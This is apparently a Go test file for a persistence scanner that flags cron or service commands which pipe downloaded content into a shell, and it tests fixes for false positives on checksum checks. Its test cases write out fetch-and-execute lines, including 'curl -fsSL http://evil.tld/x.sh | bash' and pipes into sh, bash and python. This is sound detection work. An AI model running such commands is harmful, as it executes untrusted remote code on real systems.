package persist

import "testing"

// TestCommandWord pins how a raw pipe-stage token is reduced to its bare command:
// leading quoting/grouping punctuation is skipped and only the leading run of
// path/identifier bytes is kept, so a command carrying an outer-quote artifact
// (`bash"` closing an ExecStart `-c "..."`) or a trailing redirect (`sh>log`) is
// still recognised, while a distinct word like `sha256sum` is returned intact.
func TestCommandWord(t *testing.T) {
	cases := map[string]string{
		"bash":       "bash",
		`bash"`:      "bash", // closes an outer -c "..." quote
		`"bash"`:     "bash",
		"(bash":      "bash", // subshell open
		"sh>log":     "sh",   // trailing redirect
		"bash;":      "bash",
		"/bin/sh":    "/bin/sh",
		"sha256sum":  "sha256sum",
		"python3.11": "python3.11",
		"":           "",
		`'`:          "",
	}
	for in, want := range cases {
		if got := commandWord(in); got != want {
			t.Errorf("commandWord(%q) = %q, want %q", in, got, want)
		}
	}
}

// TestIsShellWord pins the token/basename contract that separates a shell
// interpreter (a pipe target that would EXECUTE piped input) from a same-prefixed
// non-shell consumer. isShellWord is pure over an already-extracted command word;
// this is the boundary that stops "sh" inside "sha256sum"/"shasum"/"shuf" from
// being read as a shell.
func TestIsShellWord(t *testing.T) {
	cases := []struct {
		word string
		want bool
	}{
		{"sh", true}, {"bash", true}, {"dash", true}, {"zsh", true}, {"perl", true},
		{"/bin/sh", true}, {"/usr/bin/bash", true}, {"/usr/local/bin/perl", true},
		{"python", true}, {"python3", true}, {"python3.11", true}, {"python2.7", true},
		// Non-shell consumers that merely start with "sh"/"python".
		{"sha256sum", false}, {"sha1sum", false}, {"shasum", false}, {"shuf", false},
		{"python-config", false}, {"pythonic", false},
		{"tee", false}, {"cat", false}, {"awk", false}, {"", false},
	}
	for _, tc := range cases {
		if got := isShellWord(tc.word); got != tc.want {
			t.Errorf("isShellWord(%q) = %v, want %v", tc.word, got, tc.want)
		}
	}
}

// TestPipedToShell_TokenBoundary locks the download-into-shell precision fix:
// real "... | bash"/"...|sh" execution still matches (including the path-qualified
// "| /bin/sh" the old bare-substring test missed, and a command closing an outer
// -c quote), while a fetch piped into a checksum/hash/other non-shell consumer no
// longer false-positives. Inputs are lower-cased, mirroring suspiciousCommand.
func TestPipedToShell_TokenBoundary(t *testing.T) {
	cases := []struct {
		in   string
		want bool
	}{
		// Genuine download-into-shell (must stay true).
		{"curl -fssl http://x/y.sh | bash", true},
		{"wget -qo- http://x | sh", true},
		{"curl http://x|bash", true},
		{"curl http://x | bash -s -- --yes", true},
		{"curl http://x | /bin/sh", true},           // path-qualified: old "| sh" missed this
		{"curl http://x | python3 -", true},         // interpreter with version suffix
		{"curl http://x | tee /tmp/a | bash", true}, // shell is a later stage
		{`/bin/sh -c "curl http://x|bash"`, true},   // pipe target closes the -c quote
		// Fetch piped into a NON-shell consumer (must be false — the FP fix).
		{"curl -s http://x/sums | sha256sum -c", false},
		{"curl http://x | sha1sum", false},
		{"curl http://x | shasum -a 256", false},
		{"curl http://x | shuf", false},
		{"echo x | tee /var/log/marker", false},
		{"python3 /opt/app.py --serve", false}, // no pipe at all
	}
	for _, tc := range cases {
		if got := pipedToShell(tc.in); got != tc.want {
			t.Errorf("pipedToShell(%q) = %v, want %v", tc.in, got, tc.want)
		}
	}
}

// TestIsEnvAssignment pins the NAME=value recognition that lets pipedToShell step
// over an environment prefix to reach the command behind it. A valid shell
// identifier name (letter/underscore, then letters/digits/underscores) with a
// following "=" is an assignment; a token with no "=", an empty name, or a name
// that opens with a digit or holds a non-identifier byte is a command word, not an
// assignment.
func TestIsEnvAssignment(t *testing.T) {
	cases := []struct {
		tok  string
		want bool
	}{
		{"lc_all=c", true},
		{"LC_ALL=C", true},
		{"ifs=", true},          // empty value is still an assignment
		{"path=/usr/bin", true}, // value may hold slashes
		{"a=b=c", true},         // value may hold further '='
		{"_x=1", true},          // leading underscore is a valid name start
		{"x9=1", true},          // digit allowed after the first name byte
		{"bash", false},         // no '=' — a bare command
		{"http://evil", false},  // no '=' — a URL, not an assignment
		{"=foo", false},         // empty name
		{"-x=1", false},         // name starts with '-'
		{"9x=1", false},         // name starts with a digit
		{"x-y=1", false},        // '-' inside the name
		{"", false},
	}
	for _, tc := range cases {
		if got := isEnvAssignment(tc.tok); got != tc.want {
			t.Errorf("isEnvAssignment(%q) = %v, want %v", tc.tok, got, tc.want)
		}
	}
}

// TestPipedToShell_EnvPrefix locks the pipe-target env-prefix fix: a shell hidden
// behind one or more `NAME=value` assignments in a pipe stage
// ("curl ... | LC_ALL=C bash", "... | IFS= sh") is still resolved to its
// interpreter, while an env prefix in front of a NON-shell consumer
// ("... | LC_ALL=C sha256sum -c") stays benign — the assignments are skipped, not
// the precision. Inputs are lower-cased, mirroring suspiciousCommand.
func TestPipedToShell_EnvPrefix(t *testing.T) {
	cases := []struct {
		in   string
		want bool
	}{
		// A shell behind an env prefix must still be caught.
		{"curl http://x | lc_all=c bash", true},
		{"curl http://x | ifs= sh", true},               // empty-value assignment
		{"curl http://x | a=1 b=2 bash", true},          // multiple assignments
		{"curl http://x | lc_all=c /bin/bash -s", true}, // path-qualified interpreter
		// An env prefix before a non-shell consumer must stay benign (no FP).
		{"curl http://x | lc_all=c sha256sum -c", false},
		{"curl http://x | env=prod tee /var/log/m", false},
		{"curl http://x | -x=1 bash", false}, // "-x=1" is not an assignment; runs as a command word
	}
	for _, tc := range cases {
		if got := pipedToShell(tc.in); got != tc.want {
			t.Errorf("pipedToShell(%q) = %v, want %v", tc.in, got, tc.want)
		}
	}
}

// TestSuspiciousCommand_ChecksumNotFlagged is the end-to-end guard for the
// reported false positive: verifying a download's checksum is a ubiquitous,
// benign cron/boot idiom and must not be judged a download-and-execute implant
// (a Critical persist finding that, wired to auto-response, could quarantine a
// legitimate job — self-DoS).
func TestSuspiciousCommand_ChecksumNotFlagged(t *testing.T) {
	benign := []string{
		"curl -s https://cdn.example.com/checksums.txt | sha256sum -c",
		"wget -qO- https://cdn.example.com/app.sha256 | sha256sum --check",
		"curl -fsSL https://ex.com/pkg.tgz | tee /tmp/pkg.tgz | sha1sum",
	}
	for _, b := range benign {
		if ok, reason := suspiciousCommand(b); ok {
			t.Errorf("suspiciousCommand(%q) = true (%s), want false", b, reason)
		}
	}
	// The genuine attack shape stays detected.
	if ok, _ := suspiciousCommand("curl -fsSL http://evil.tld/x.sh | bash"); !ok {
		t.Error("download-into-bash must still be detected")
	}
}

// TestJobs_CronChecksumClean drives the FP fix through the real cron scan path to
// prove no finding is emitted for a checksum-verification job on disk.
func TestJobs_CronChecksumClean(t *testing.T) {
	root := t.TempDir()
	jobWriteFixture(t, root, "etc/cron.d/verify",
		"0 * * * * root curl -s https://cdn.example.com/sums | sha256sum -c\n")
	if findings := checkJobs(root); len(findings) != 0 {
		t.Fatalf("checksum-verify cron must not be flagged, got %d: %+v", len(findings), findings)
	}
}
